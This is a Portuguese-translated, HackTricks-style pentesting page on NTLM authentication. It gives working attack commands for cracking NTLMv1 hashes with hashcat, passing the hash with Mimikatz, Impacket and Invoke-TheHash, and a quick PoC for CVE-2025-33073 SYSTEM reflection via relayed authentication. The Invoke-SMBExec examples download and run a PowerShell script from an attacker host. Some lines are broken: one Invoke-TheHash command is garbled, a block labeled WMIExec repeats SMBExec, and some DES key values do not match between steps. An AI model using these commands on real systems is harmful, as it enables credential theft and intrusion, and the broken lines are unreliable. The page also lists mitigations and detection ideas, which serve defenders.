# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

Em ambientes onde **Windows XP e Server 2003** estão em uso, são utilizados hashes LM (Lan Manager), embora seja amplamente reconhecido que podem ser facilmente comprometidos. Um hash LM específico, `AAD3B435B51404EEAAD3B435B51404EE`, indica uma situação em que o LM não é usado, representando o hash de uma cadeia vazia.

Por padrão, o protocolo de autenticação **Kerberos** é o método principal utilizado. O NTLM (NT LAN Manager) é usado em circunstâncias específicas: ausência do Active Directory, inexistência do domínio, falha do Kerberos devido a uma configuração incorreta ou tentativas de conexão usando um endereço IP em vez de um nome de host válido.

A presença do cabeçalho **"NTLMSSP"** nos pacotes de rede indica um processo de autenticação NTLM.

O suporte aos protocolos de autenticação LM, NTLMv1 e NTLMv2 é fornecido por uma DLL específica localizada em `%windir%\Windows\System32\msv1\_0.dll`.

**Pontos principais**:

- Os hashes LM são vulneráveis, e um hash LM vazio (`AAD3B435B51404EEAAD3B435B51404EE`) indica que ele não é usado.
- Kerberos é o método de autenticação padrão, e o NTLM é usado apenas em determinadas condições.
- Os pacotes de autenticação NTLM podem ser identificados pelo cabeçalho "NTLMSSP".
- Os protocolos LM, NTLMv1 e NTLMv2 são compatíveis com o arquivo de sistema `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 e NTLMv2

É possível verificar e configurar qual protocolo será usado:

### <span class="translation-source-anchor" id="gui"></span>Interface gráfica

Execute _secpol.msc_ -> Políticas locais -> Opções de segurança -> Segurança de rede: nível de autenticação do LAN Manager. Há 6 níveis (de 0 a 5).

![LM, NTLMv1 e NTLMv2 - Interface gráfica: execute secpol.msc - Políticas locais - Opções de segurança - Segurança de rede: nível de autenticação do LAN Manager. Há 6 níveis (de 0 a 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Registro

Isso definirá o nível 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Valores possíveis:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Esquema básico de autenticação de domínio NTLM

1. O **usuário** informa suas **credenciais**
2. A máquina cliente **envia uma solicitação de autenticação** , enviando o **nome do domínio** e o **nome de usuário**
3. O **servidor** envia o **desafio**
4. O **cliente criptografa** o **desafio** usando o hash da senha como chave e o envia como resposta
5. O **servidor envia** ao **controlador de domínio** o **nome do domínio, o nome de usuário, o desafio e a resposta**. Se **não houver** um Active Directory configurado ou se o nome do domínio for o nome do servidor, as credenciais são **verificadas localmente**.
6. O **controlador de domínio verifica se está tudo correto** e envia as informações ao servidor

O **servidor** e o **controlador de domínio** podem criar um **canal seguro** por meio do servidor **Netlogon** , pois o controlador de domínio conhece a senha do servidor (ela está no banco de dados **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Esquema de autenticação NTLM local

A autenticação é como a mencionada **anteriormente, mas** o **servidor** conhece o **hash do usuário** que tenta se autenticar no arquivo **SAM** . Assim, em vez de consultar o controlador de domínio, o **servidor verifica por conta própria** se o usuário pode se autenticar.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Desafio NTLMv1

O **desafio tem 8 bytes** e a **resposta tem 24 bytes** .

O **hash NT (16 bytes)** é dividido em **3 partes de 7 bytes cada** (7B + 7B + (2B+0x00\*5)): a **última parte é preenchida com zeros**. Em seguida, o **desafio** é **cifrado separadamente** com cada parte, e os bytes **cifrados resultantes** são **concatenados**. Total: 8B + 8B + 8B = 24 bytes.

**Problemas**:

- Falta de **aleatoriedade**
- As 3 partes podem ser **atacadas separadamente** para encontrar o hash NT
- **DES pode ser quebrado**
- A terceira chave é sempre composta por **5 zeros**.
- Dado o **mesmo desafio** , a **resposta** será a **mesma**. Assim, você pode enviar à vítima a string "**1122334455667788**" como **desafio** e atacar a resposta usando **tabelas rainbow pré-computadas**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Ataque NTLMv1

A delegação irrestrita é menos comum em ambientes modernos, mas um **serviço de Spooler de Impressão** acessível ainda pode ser usado indevidamente para forçar a autenticação em um host desse tipo.

Você pode abusar de algumas credenciais/sessões que já possui no AD para **solicitar que a impressora se autentique** em um **host sob seu controle**. Então, usando `metasploit auxiliary/server/capture/smb` ou `responder`, você pode **definir o desafio de autenticação como 1122334455667788**, capturar a tentativa de autenticação e, se ela tiver sido feita usando **NTLMv1** , poderá **quebrá-la**.\
Se você estiver usando `responder`, pode tentar **usar a flag `--lm`** para tentar **rebaixar** a **autenticação**.\
_Observe que, para essa técnica, a autenticação deve ser realizada usando NTLMv1 (NTLMv2 não é válido)._

Lembre-se de que a impressora usará a conta do computador durante a autenticação, e as contas de computador usam **senhas longas e aleatórias** que você **provavelmente não conseguirá quebrar** usando **dicionários** comuns. Mas a autenticação **NTLMv1** **usa DES** ([mais informações aqui](#ntlmv1-challenge)), portanto, usando serviços especialmente dedicados a quebrar DES, você conseguirá quebrá-la (você pode usar [https://crack.sh/](https://crack.sh) ou [https://ntlmv1.com/](https://ntlmv1.com), por exemplo).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Ataque NTLMv1 com hashcat

O NTLMv1 também pode ser atacado com o [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), que converte mensagens NTLMv1 capturadas em formatos adequados para o Hashcat.<sup>[[1]](#references)</sup>

O comando

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

produziria o seguinte:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Crie um arquivo com o conteúdo de:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Execute o hashcat (a execução distribuída é melhor, usando uma ferramenta como o hashtopolis), pois, caso contrário, isso levará vários dias.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

Neste caso, sabemos que a senha é password, então vamos trapacear para fins de demonstração:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Agora precisamos usar os hashcat-utilities para converter as chaves DES quebradas em partes do hash NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Por fim, a última parte:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Combine-as:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Desafio NTLMv2

O **comprimento do desafio é de 8 bytes** e **são enviadas 2 respostas**: uma tem **24 bytes** de comprimento e o comprimento da **outra** é **variável**.

**A primeira resposta** é criada cifrando com **HMAC_MD5** a **string** composta pelo **cliente e o domínio** e usando como **chave** o **hash MD4** do **hash NT**. Em seguida, o **resultado** será usado como **chave** para cifrar o **desafio** usando **HMAC_MD5** . A isso, **será acrescentado um desafio do cliente de 8 bytes**. Total: 24 B.

A **segunda resposta** é criada usando **vários valores** (um novo desafio do cliente, um **carimbo de data/hora** para evitar **ataques de repetição**...)

Se você tiver um **PCAP contendo uma troca de autenticação bem-sucedida**, extraia o domínio, o nome de usuário, o desafio do servidor e a resposta NTLMv2, formate a captura para o Hashcat e use o modo `5600` para tentar recuperar a senha. O tutorial prático arquivado mantém o procedimento de extração dos campos dos pacotes, enquanto os exemplos do Hashcat definem o formato atualmente aceito.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Passar o hash

**Depois de obter o hash da vítima**, você pode usá-lo para **se passar por ela** .\
Você precisa usar uma **ferramenta** que **realize** a **autenticação NTLM usando** esse **hash**, **ou** pode criar um novo **sessionlogon** e **injetar** esse **hash** no **LSASS**, para que, sempre que uma **autenticação NTLM for realizada**, esse **hash seja usado.** É isso que o mimikatz faz.

**Lembre-se de que você também pode realizar ataques Pass-the-Hash usando contas de computador.**

### **Mimikatz**

**Precisa ser executado como administrador**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Isso inicia um processo como o usuário local atual, enquanto o LSASS associa as credenciais fornecidas ao logon de rede de saída. Você pode então acessar recursos de rede como o usuário fornecido, de forma semelhante a `runas /netonly`, sem conhecer a senha em texto simples.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash no Linux

Você pode obter execução de código em máquinas Windows usando Pass-the-Hash a partir do Linux.\
[**Veja exemplos práticos de execução de Pass-the-Hash com o Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Ferramentas compiladas do Impacket para Windows

Você pode baixar[ os binários do Impacket para Windows aqui](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (Neste caso, é preciso especificar um comando; cmd.exe e powershell.exe não são válidos para obter um shell interativo)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Existem vários outros binários do Impacket...

### Invoke-TheHash

Você pode obter os scripts do PowerShell aqui: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Esta função combina os modos anteriores. Você pode informar **vários hosts**, excluir alvos específicos e escolher _SMBExec, WMIExec, SMBClient,_ ou _SMBEnum_. Se você selecionar **SMBExec** ou **WMIExec** sem um parâmetro _**Command**_ , isso apenas verifica se você tem permissões suficientes.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Passar o hash com Evil-WinRM](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Editor de Credenciais do Windows (WCE)

**Precisa ser executado como administrador**

Esta ferramenta faz o mesmo que o mimikatz (modifica a memória do LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Execução remota manual do Windows com nome de usuário e senha


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Extraindo credenciais de um host Windows

Para mais informações, consulte [**Roubo de credenciais do Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Ataque Internal Monologue

O ataque Internal Monologue é uma técnica furtiva de extração de credenciais que permite a um invasor obter hashes NTLM da máquina da vítima **sem interagir diretamente com o processo LSASS**. Ao contrário do Mimikatz, que lê hashes diretamente da memória e é frequentemente bloqueado por soluções de segurança de endpoints ou pelo Credential Guard, esse ataque utiliza **chamadas locais ao pacote de autenticação NTLM (MSV1_0) por meio da Security Support Provider Interface (SSPI)**. Primeiro, o invasor **rebaixa as configurações do NTLM** (por exemplo, LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic) para garantir que o NetNTLMv1 seja permitido. Em seguida, ele personifica tokens de usuário existentes obtidos de processos em execução e aciona a autenticação NTLM localmente para gerar respostas NetNTLMv1 usando um desafio conhecido.<sup>[[4]](#references)</sup>

Após capturar essas respostas NetNTLMv1, o invasor pode recuperar rapidamente os hashes NTLM originais usando **tabelas rainbow pré-computadas**, permitindo outros ataques Pass-the-Hash para movimentação lateral. É importante ressaltar que o ataque Internal Monologue permanece furtivo porque não gera tráfego de rede, injeta código nem aciona despejos diretos de memória, o que o torna mais difícil de detectar pelos defensores em comparação com métodos tradicionais como o Mimikatz.

Se o NetNTLMv1 não for aceito — devido a políticas de segurança impostas —, o invasor poderá não conseguir obter uma resposta NetNTLMv1.

Para lidar com esse caso, a ferramenta Internal Monologue foi atualizada: ela adquire dinamicamente um token de servidor usando `AcceptSecurityContext()` para ainda **capturar respostas NetNTLMv2** caso o NetNTLMv1 falhe. Embora o NetNTLMv2 seja muito mais difícil de decifrar, ele ainda abre caminho para ataques de retransmissão ou força bruta offline em casos limitados.

O PoC pode ser encontrado em **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Retransmissão NTLM e Responder

**Leia aqui um guia mais detalhado sobre como realizar esses ataques:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Analisar desafios NTLM de uma captura de rede

**Você pode usar** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>NTLM e Kerberos *Reflection* por meio de SPNs serializados (CVE-2025-33073)

O Windows contém várias mitigações que tentam impedir ataques de *reflexão* , nos quais uma autenticação NTLM (ou Kerberos) originada em um host é retransmitida de volta para o **mesmo** host para obter privilégios SYSTEM.  

A Microsoft interrompeu a maioria das cadeias públicas com MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) e patches posteriores, no entanto, **CVE-2025-33073** mostra que ainda é possível contornar as proteções abusando da forma como o **cliente SMB trunca os Nomes Principais de Serviço (SPNs)** que contêm informações de destino *empacotadas* (serializadas).<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Resumo do bug
1. Um invasor registra um **registro A de DNS** cujo rótulo codifica um SPN empacotado – por exemplo,
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. A vítima é induzida a se autenticar nesse nome de host (PetitPotam, DFSCoerce etc.).
3. Quando o cliente SMB passa a cadeia de destino `cifs/srv11UWhRCAAAAA…` para `lsasrv!LsapCheckMarshalledTargetInfo`, a chamada a `CredUnmarshalTargetInfo` **remove** o blob serializado, deixando **`cifs/srv1`**.
4. `msv1_0!SspIsTargetLocalhost` (ou o equivalente do Kerberos) passa a considerar o destino como *localhost* , porque a parte curta do nome do host corresponde ao nome do computador (`SRV1`).
5. Consequentemente, o servidor define `NTLMSSP_NEGOTIATE_LOCAL_CALL` e injeta o **token de acesso SYSTEM do LSASS** no contexto (para Kerberos, é criada uma chave de subsessão marcada como SYSTEM).
6. A retransmissão dessa autenticação com `ntlmrelayx.py` **ou** `krbrelayx.py` concede privilégios SYSTEM completos no mesmo host.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>PoC rápida
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Patch e medidas de mitigação
* O patch KB para **CVE-2025-33073** adiciona uma verificação em `mrxsmb.sys::SmbCeCreateSrvCall` que bloqueia qualquer conexão SMB cujo destino contenha informações empacotadas (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Imponha a **assinatura SMB** nos destinos de retransmissão SMB. Para outros destinos, avalie os requisitos de assinatura ou Proteção Estendida do próprio protocolo e o nível de patches; a assinatura SMB, por si só, não determina se é possível uma retransmissão de WinRM por HTTPS.
* Monitore registros DNS semelhantes a `*<base64>...*` e bloqueie vetores de coerção (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Ideias de detecção
* Capturas de rede com `NTLMSSP_NEGOTIATE_LOCAL_CALL` em que o IP do cliente ≠ o IP do servidor.
* Mensagem AP-REQ do Kerberos contendo uma chave de subsessão e um principal de cliente igual ao nome do host.
* Logons SYSTEM dos eventos 4624/4648 do Windows seguidos imediatamente por gravações SMB remotas do mesmo host.<sup>[[5]](#references)</sup>

Um nome DNS serializado com informações de destino também pode direcionar a autenticação coagida a um invasor para uma **retransmissão entre protocolos** a um endpoint de inscrição Web do AD CS. Este é um resultado distinto da reflexão no mesmo host: as [condições de inscrição ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), os direitos de gravação no DNS, um caminho de coerção e o nível de patches do destino devem ser avaliados de forma independente.

Para a variante de reflexão local de **março de 2026** , que abusa de **portas arbitrárias do SMB** e da **reutilização de conexões TCP** para alcançar `NT AUTHORITY\SYSTEM`, consulte:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referências
- [1] [evilmog/ntlmv1-multi – kit de ferramentas NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashes de exemplo do Hashcat – NetNTLMv2 (modo 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – Utilitários PowerShell para Pass the Hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Ataque de monólogo interno: recuperando hashes NTLM sem tocar no LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [A reflexão NTLM está morta, vida longa à reflexão NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Quebrando um hash NTLMv2 – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
